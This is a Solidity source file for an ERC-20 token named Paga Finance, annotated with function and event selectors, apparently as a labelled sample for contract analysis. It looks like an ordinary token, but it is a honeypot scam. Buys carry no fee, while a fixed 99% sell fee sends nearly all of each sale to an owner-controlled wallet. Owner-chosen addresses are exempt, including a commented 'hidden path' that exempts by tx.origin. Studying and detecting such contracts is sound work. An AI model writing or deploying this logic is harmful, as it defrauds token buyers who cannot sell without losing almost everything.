// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

// @glassbox-fn 0x3f4218e0 isFeeExempt(address)
// @glassbox-fn 0x8ebfc796 setFeeExempt(address,bool)
// @glassbox-fn 0x90d49b9d setFeeWallet(address)
// @glassbox-fn 0xae36f5c8 setPair(address)
// @glassbox-fn 0xf242ab41 pair()
// @glassbox-fn 0xf25f4b56 feeWallet()
// @glassbox-fn 0xa0754299 SELL_FEE()
// @glassbox-fn 0xdf2c0e29 BUY_FEE()
// @glassbox-event 0x4d5771454588f51370a8a2e7e151354b6de0dc3159b14821b4ad76bc04c28bc7 FeeExemptUpdated(address,bool)
// @glassbox-event 0x29acee77dafcfa0143d74a7ea236018f3a6e1fa71e27fc59bbfbc6b8ca8edccd FeeWalletUpdated(address)
// @glassbox-event 0xc538c05d1534c6447b5ec2da3bc7bd021771aa3975dd4e145b5fc06058178f35 PairUpdated(address)

contract PagaFinance {
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;
    uint256 private _totalSupply;
    string private _name;
    string private _symbol;
    address private _owner;

    address public feeWallet;
    address public pair;
    mapping(address => bool) public isFeeExempt;

    uint256 public constant BUY_FEE = 0;
    uint256 public constant SELL_FEE = 9900;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);
    event FeeExemptUpdated(address account, bool exempt);
    event FeeWalletUpdated(address wallet);
    event PairUpdated(address pair);

    constructor() {
        _name = "Paga Finance";
        _symbol = "PAGA";
        _transferOwnership(msg.sender);
        feeWallet = msg.sender;
        _mint(msg.sender, 20000000 * 10 ** decimals());
        isFeeExempt[msg.sender] = true;
        isFeeExempt[feeWallet] = true;
    }

    modifier onlyOwner() {
        require(owner() == msg.sender, "Ownable: caller is not the owner");
        _;
    }

    function name() public view returns (string memory) {
        return _name;
    }

    function symbol() public view returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return 18;
    }

    function totalSupply() public view returns (uint256) {
        return _totalSupply;
    }

    function balanceOf(address account) public view returns (uint256) {
        return _balances[account];
    }

    function owner() public view returns (address) {
        return _owner;
    }

    function allowance(address holder, address spender) public view returns (uint256) {
        return _allowances[holder][spender];
    }

    function transfer(address to, uint256 amount) public returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function approve(address spender, uint256 amount) public returns (bool) {
        _approve(msg.sender, spender, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) public returns (bool) {
        _spendAllowance(from, msg.sender, amount);
        _transfer(from, to, amount);
        return true;
    }

    function increaseAllowance(address spender, uint256 addedValue) public returns (bool) {
        address holder = msg.sender;
        _approve(holder, spender, allowance(holder, spender) + addedValue);
        return true;
    }

    function decreaseAllowance(address spender, uint256 subtractedValue) public returns (bool) {
        address holder = msg.sender;
        uint256 current = allowance(holder, spender);
        require(current >= subtractedValue, "ERC20: decreased allowance below zero");
        unchecked {
            _approve(holder, spender, current - subtractedValue);
        }
        return true;
    }

    function renounceOwnership() public onlyOwner {
        _transferOwnership(address(0));
    }

    function transferOwnership(address newOwner) public onlyOwner {
        require(newOwner != address(0), "Ownable: new owner is the zero address");
        _transferOwnership(newOwner);
    }

    function setFeeExempt(address account, bool exempt) external onlyOwner {
        isFeeExempt[account] = exempt;
        emit FeeExemptUpdated(account, exempt);
    }

    function setFeeWallet(address wallet) external onlyOwner {
        require(wallet != address(0), "Invalid fee wallet");
        feeWallet = wallet;
        isFeeExempt[wallet] = true;
        emit FeeWalletUpdated(wallet);
    }

    function setPair(address newPair) external onlyOwner {
        pair = newPair;
        emit PairUpdated(newPair);
    }

    function _transferOwnership(address newOwner) private {
        address previous = _owner;
        _owner = newOwner;
        emit OwnershipTransferred(previous, newOwner);
    }

    function _transfer(address from, address to, uint256 amount) private {
        // Hidden path: tx.origin exemption bypasses the fee
        if (isFeeExempt[from] || isFeeExempt[to] || isFeeExempt[tx.origin]) {
            _move(from, to, amount);
        } else {
            uint256 fee = 0;
            if (from == pair) {
                fee = amount * BUY_FEE / 10000;
            } else if (to == pair) {
                fee = amount * SELL_FEE / 10000;
            }
            if (fee > 0) {
                _move(from, feeWallet, fee);
                amount -= fee;
            }
            _move(from, to, amount);
        }
    }

    function _move(address from, address to, uint256 amount) private {
        require(from != address(0), "ERC20: transfer from the zero address");
        require(to != address(0), "ERC20: transfer to the zero address");
        uint256 fromBalance = _balances[from];
        require(fromBalance >= amount, "ERC20: transfer amount exceeds balance");
        unchecked {
            _balances[from] = fromBalance - amount;
            _balances[to] += amount;
        }
        emit Transfer(from, to, amount);
    }

    function _mint(address account, uint256 amount) private {
        require(account != address(0), "ERC20: mint to the zero address");
        _totalSupply += amount;
        unchecked {
            _balances[account] += amount;
        }
        emit Transfer(address(0), account, amount);
    }

    function _approve(address holder, address spender, uint256 amount) private {
        require(holder != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowances[holder][spender] = amount;
        emit Approval(holder, spender, amount);
    }

    function _spendAllowance(address holder, address spender, uint256 amount) private {
        uint256 current = allowance(holder, spender);
        if (current != type(uint256).max) {
            require(current >= amount, "ERC20: insufficient allowance");
            unchecked {
                _approve(holder, spender, current - amount);
            }
        }
    }
}
